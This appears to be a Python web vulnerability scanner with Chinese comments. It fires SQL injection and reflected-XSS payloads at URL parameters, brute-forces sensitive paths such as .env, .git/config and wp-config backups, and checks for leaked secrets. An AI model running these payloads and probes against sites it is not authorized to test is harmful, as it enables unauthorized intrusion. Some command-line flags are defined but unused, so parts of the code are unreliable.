#!/usr/bin/env python3
"""
Web Security Scanner - Web 安全扫描器
支持:
  - SQL 注入检测
  - XSS 跨站脚本检测
  - 目录/文件暴力发现
  - 敏感信息泄露检测
"""

import requests
import argparse
import sys
import re
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, quote
from typing import List, Dict, Set, Optional


# ========== SQL 注入载荷 ==========
SQLI_PAYLOADS = [
    # 错误型
    "'", '"', '`',
    "1' OR '1'='1", "1\" OR \"1\"=\"1",
    "1' OR 1=1--", "1\" OR 1=1--",
    "1' AND 1=1--", "1' AND 1=0--",
    # Union 型
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    # 数据库指纹
    "' OR 1=1 --", "' OR 'a'='a' --",
    # 堆叠查询
    "'; SELECT SLEEP(5)--",
    "'; WAITFOR DELAY '0:0:5'--",
    # 布尔盲注
    "1' AND '1'='1", "1' AND '1'='2",
]

# SQL 错误特征
SQLI_ERROR_PATTERNS = [
    r"SQL syntax.*MySQL", r"Warning.*mysql_", r"MySQLSyntaxErrorException",
    r"valid MySQL result", r"PostgreSQL.*ERROR", r"Warning.*\Wpg_\S+",
    r"Oracle error", r"ORA-\d{5}", r"Microsoft OLE DB.*SQL Server",
    r"Unclosed quotation mark", r"SQLite/JDBCDriver", r"SQLite\.Exception",
    r"System\.Data\.SqlClient\.SqlException", r"Unclosed quotation mark after",
    r"'(''|')' is not recognized", r"near \"\S+\": syntax error",
    r"column .* does not exist", r"ADODB\.Field error",
    r"Microsoft JET Database Engine error", r"odbc_exec\(\)",
    r"DB2 SQL error", r"Dynamic SQL Error",
]


# ========== XSS 检测载荷 ==========
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror='alert(1)'>",
    "<svg onload='alert(1)'>",
    "javascript:alert(1)",
    "'><script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "';alert(1);//",
    "<body onload=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<details open ontoggle=alert(1)>",
]

# ========== 常见目录/路径 ==========
COMMON_PATHS = [
    'admin/', 'login/', 'wp-admin/', 'phpmyadmin/', '.git/HEAD',
    '.env', '.git/config', 'backup/', 'backups/', '.svn/entries',
    'robots.txt', 'sitemap.xml', 'crossdomain.xml', 'config.php',
    'admin.php', 'config.php.bak', 'config.php~', 'config.php.save',
    'wp-config.php', 'wp-config.php.bak', '.DS_Store', 'phpinfo.php',
    'info.php', 'test.php', 'debug/', '.well-known/security.txt',
    '.htaccess', 'server-status', 'server-info',
    'api/', 'api/v1/', 'swagger/', 'swagger-ui.html',
    'actuator/health', 'actuator/info', 'api-docs', 'v2/api-docs',
    '.gitignore', 'README.md', 'CHANGELOG.md', 'package.json',
    'composer.json', 'Gemfile', 'Dockerfile', 'docker-compose.yml',
    'web.config', 'WEB-INF/web.xml', 'META-INF/MANIFEST.MF',
    'console/', 'manager/html', 'jmx-console/', 'invoker/JMXInvokerServlet',
]


class WebSecurityScanner:
    """Web 安全扫描引擎"""

    def __init__(self, base_url: str, timeout: int = 10,
                 threads: int = 10, verbose: bool = False):
        self.base_url = base_url.rstrip('/')
        self.timeout = timeout
        self.threads = threads
        self.verbose = verbose
        self.session = requests.Session()
        self.session.headers['User-Agent'] = (
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
            'AppleWebKit/537.36 (KHTML, like Gecko) '
            'Chrome/120.0.0.0 Safari/537.36'
        )
        self.findings: List[Dict] = []

    def log(self, level: str, msg: str):
        prefix = {'info': '[*]', 'found': '[+]', 'error': '[!]', 'debug': '[D]'}
        print(f"  {prefix.get(level, '[*]')} {msg}")

    def _get(self, url: str, params: dict = None) -> Optional[requests.Response]:
        try:
            return self.session.get(url, params=params,
                                    timeout=self.timeout,
                                    allow_redirects=True,
                                    verify=False)
        except requests.RequestException as e:
            if self.verbose:
                self.log('debug', f"请求失败 {url}: {e}")
            return None

    def scan_sqli_url(self, url: str) -> List[Dict]:
        """检测 URL 参数中的 SQL 注入"""
        results = []
        parsed = urlparse(url)
        if not parsed.query:
            return results

        params = parse_qs(parsed.query, keep_blank_values=True)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        for param_name in params:
            for payload in SQLI_PAYLOADS[:8]:  # 限制载荷数量
                test_params = {k: v[0] for k, v in params.items()}
                test_params[param_name] = payload
                test_url = f"{base_url}?{urlencode(test_params)}"

                resp = self._get(test_url)
                if not resp:
                    continue

                content = resp.text[:5000]
                for pattern in SQLI_ERROR_PATTERNS:
                    if re.search(pattern, content, re.IGNORECASE):
                        results.append({
                            'type': 'SQL Injection (Error-Based)',
                            'param': param_name,
                            'payload': payload,
                            'url': test_url,
                            'evidence': pattern,
                        })
                        break

                # 时间盲注检测 (响应时间异常)
                resp_time = resp.elapsed.total_seconds()
                if resp_time > 4.5 and 'sleep' in payload.lower():
                    results.append({
                        'type': 'SQL Injection (Time-Based Blind)',
                        'param': param_name,
                        'payload': payload,
                        'url': test_url,
                        'evidence': f"响应时间: {resp_time:.2f}s",
                    })

        return results

    def scan_xss(self, url: str) -> List[Dict]:
        """检测 XSS 跨站脚本"""
        results = []
        parsed = urlparse(url)
        if not parsed.query:
            return results

        params = parse_qs(parsed.query, keep_blank_values=True)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        for param_name in params:
            for payload in XSS_PAYLOADS[:5]:
                test_params = {k: v[0] for k, v in params.items()}
                test_params[param_name] = payload
                test_url = f"{base_url}?{urlencode(test_params)}"

                resp = self._get(test_url)
                if not resp:
                    continue

                # 检查载荷是否被反射
                if payload in resp.text:
                    # 进一步检查是否被转义
                    escaped = payload.replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;')
                    if escaped not in resp.text and payload in resp.text:
                        results.append({
                            'type': 'XSS (Reflected)',
                            'param': param_name,
                            'payload': payload,
                            'url': test_url,
                            'evidence': '载荷未转义反射',
                        })

        return results

    def scan_directory(self) -> List[Dict]:
        """目录/文件暴力发现"""
        results = []

        def check_path(path: str):
            url = urljoin(self.base_url + '/', path)
            try:
                resp = self.session.head(url, timeout=self.timeout,
                                         allow_redirects=False, verify=False)
                status = resp.status_code
                if status in (200, 301, 302, 403, 401):
                    return {
                        'type': 'Directory Discovery',
                        'path': path,
                        'url': url,
                        'status_code': status,
                        'evidence': f"HTTP {status}",
                    }
            except requests.RequestException:
                pass
            return None

        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = {executor.submit(check_path, p): p for p in COMMON_PATHS}
            for future in as_completed(futures):
                result = future.result()
                if result:
                    results.append(result)

        return results

    def scan_sensitive_info(self) -> List[Dict]:
        """检测敏感信息泄露"""
        results = []
        # 检测 robots.txt 中的敏感路径
        robots_url = urljoin(self.base_url, '/robots.txt')
        resp = self._get(robots_url)
        if resp and resp.status_code == 200:
            disallowed = re.findall(r'Disallow:\s*(/\S*)', resp.text)
            for path in disallowed[:10]:
                results.append({
                    'type': 'Sensitive Info (robots.txt)',
                    'path': path,
                    'evidence': f"robots.txt Disallow: {path}",
                })

        # 检测 .git 泄露
        git_url = urljoin(self.base_url, '/.git/HEAD')
        resp = self._get(git_url)
        if resp and resp.status_code == 200 and 'ref:' in resp.text[:50]:
            results.append({
                'type': 'Sensitive Info (.git exposed)',
                'path': '/.git/',
                'evidence': '.git/HEAD 可访问',
            })

        # 检测 .env 文件泄露
        env_url = urljoin(self.base_url, '/.env')
        resp = self._get(env_url)
        if resp and resp.status_code == 200:
            if any(k in resp.text[:500] for k in ('DB_', 'APP_KEY', 'SECRET', 'PASSWORD')):
                results.append({
                    'type': 'Sensitive Info (.env exposed)',
                    'path': '/.env',
                    'evidence': '.env 文件包含密钥信息',
                })

        return results

    def full_scan(self, url: str) -> Dict:
        """执行完整扫描"""
        print(f"\n{'='*60}")
        print(f"  Web 安全扫描报告")
        print(f"  目标: {self.base_url}")
        print(f"{'='*60}")

        findings = []

        # SQLi
        print(f"\n  [SQL 注入检测]")
        sqli_results = self.scan_sqli_url(url)
        findings.extend(sqli_results)
        for f in sqli_results:
            self.log('found', f"{f['type']} | 参数: {f['param']} | {f['evidence']}")
        if not sqli_results:
            self.log('info', '未发现 SQL 注入漏洞')

        # XSS
        print(f"\n  [XSS 跨站脚本检测]")
        xss_results = self.scan_xss(url)
        findings.extend(xss_results)
        for f in xss_results:
            self.log('found', f"{f['type']} | 参数: {f['param']}")
        if not xss_results:
            self.log('info', '未发现 XSS 漏洞')

        # Directory
        print(f"\n  [目录发现]")
        dir_results = self.scan_directory()
        findings.extend(dir_results)
        for f in dir_results:
            self.log('found', f"HTTP {f['status_code']} | {f['path']}")
        self.log('info', f"发现 {len(dir_results)} 个可访问路径")

        # Sensitive
        print(f"\n  [敏感信息泄露检测]")
        sensitive_results = self.scan_sensitive_info()
        findings.extend(sensitive_results)
        for f in sensitive_results:
            self.log('found', f"{f['type']} | {f.get('path', '')}")
        if not sensitive_results:
            self.log('info', '未发现敏感信息泄露')

        # 摘要
        print(f"\n{'='*60}")
        severity_counts = {}
        for f in findings:
            t = f['type'].split('(')[0].strip()
            severity_counts[t] = severity_counts.get(t, 0) + 1
        print(f"  总发现: {len(findings)} 项")
        for k, v in severity_counts.items():
            print(f"    {k}: {v}")
        print(f"{'='*60}\n")

        return {'url': self.base_url, 'findings': findings, 'total': len(findings)}


def main():
    parser = argparse.ArgumentParser(description='Web Security Scanner')
    parser.add_argument('url', help='目标 URL (含参数)')
    parser.add_argument('-T', '--timeout', type=int, default=10, help='请求超时 (秒)')
    parser.add_argument('-t', '--threads', type=int, default=10, help='并发线程数')
    parser.add_argument('-v', '--verbose', action='store_true', help='详细输出')
    parser.add_argument('--no-sqli', action='store_true', help='跳过 SQL 注入检测')
    parser.add_argument('--no-xss', action='store_true', help='跳过 XSS 检测')
    parser.add_argument('--no-dir', action='store_true', help='跳过目录发现')
    parser.add_argument('--dir-only', action='store_true', help='仅目录发现')
    parser.add_argument('-o', '--output', help='输出 JSON 报告')
    args = parser.parse_args()

    # 禁用 SSL 警告
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    scanner = WebSecurityScanner(args.url, args.timeout, args.threads, args.verbose)

    if args.dir_only:
        print(f"\n[*] 目录发现模式: {args.url}")
        results = scanner.scan_directory()
        for r in results:
            scanner.log('found', f"HTTP {r['status_code']} | {r['path']}")
        scanner.log('info', f"共发现 {len(results)} 个路径")
    else:
        report = scanner.full_scan(args.url)

    if args.output:
        import json
        with open(args.output, 'w') as f:
            json.dump(report, f, indent=2, ensure_ascii=False)
        print(f"[*] 报告已保存到: {args.output}")


if __name__ == '__main__':
    main()
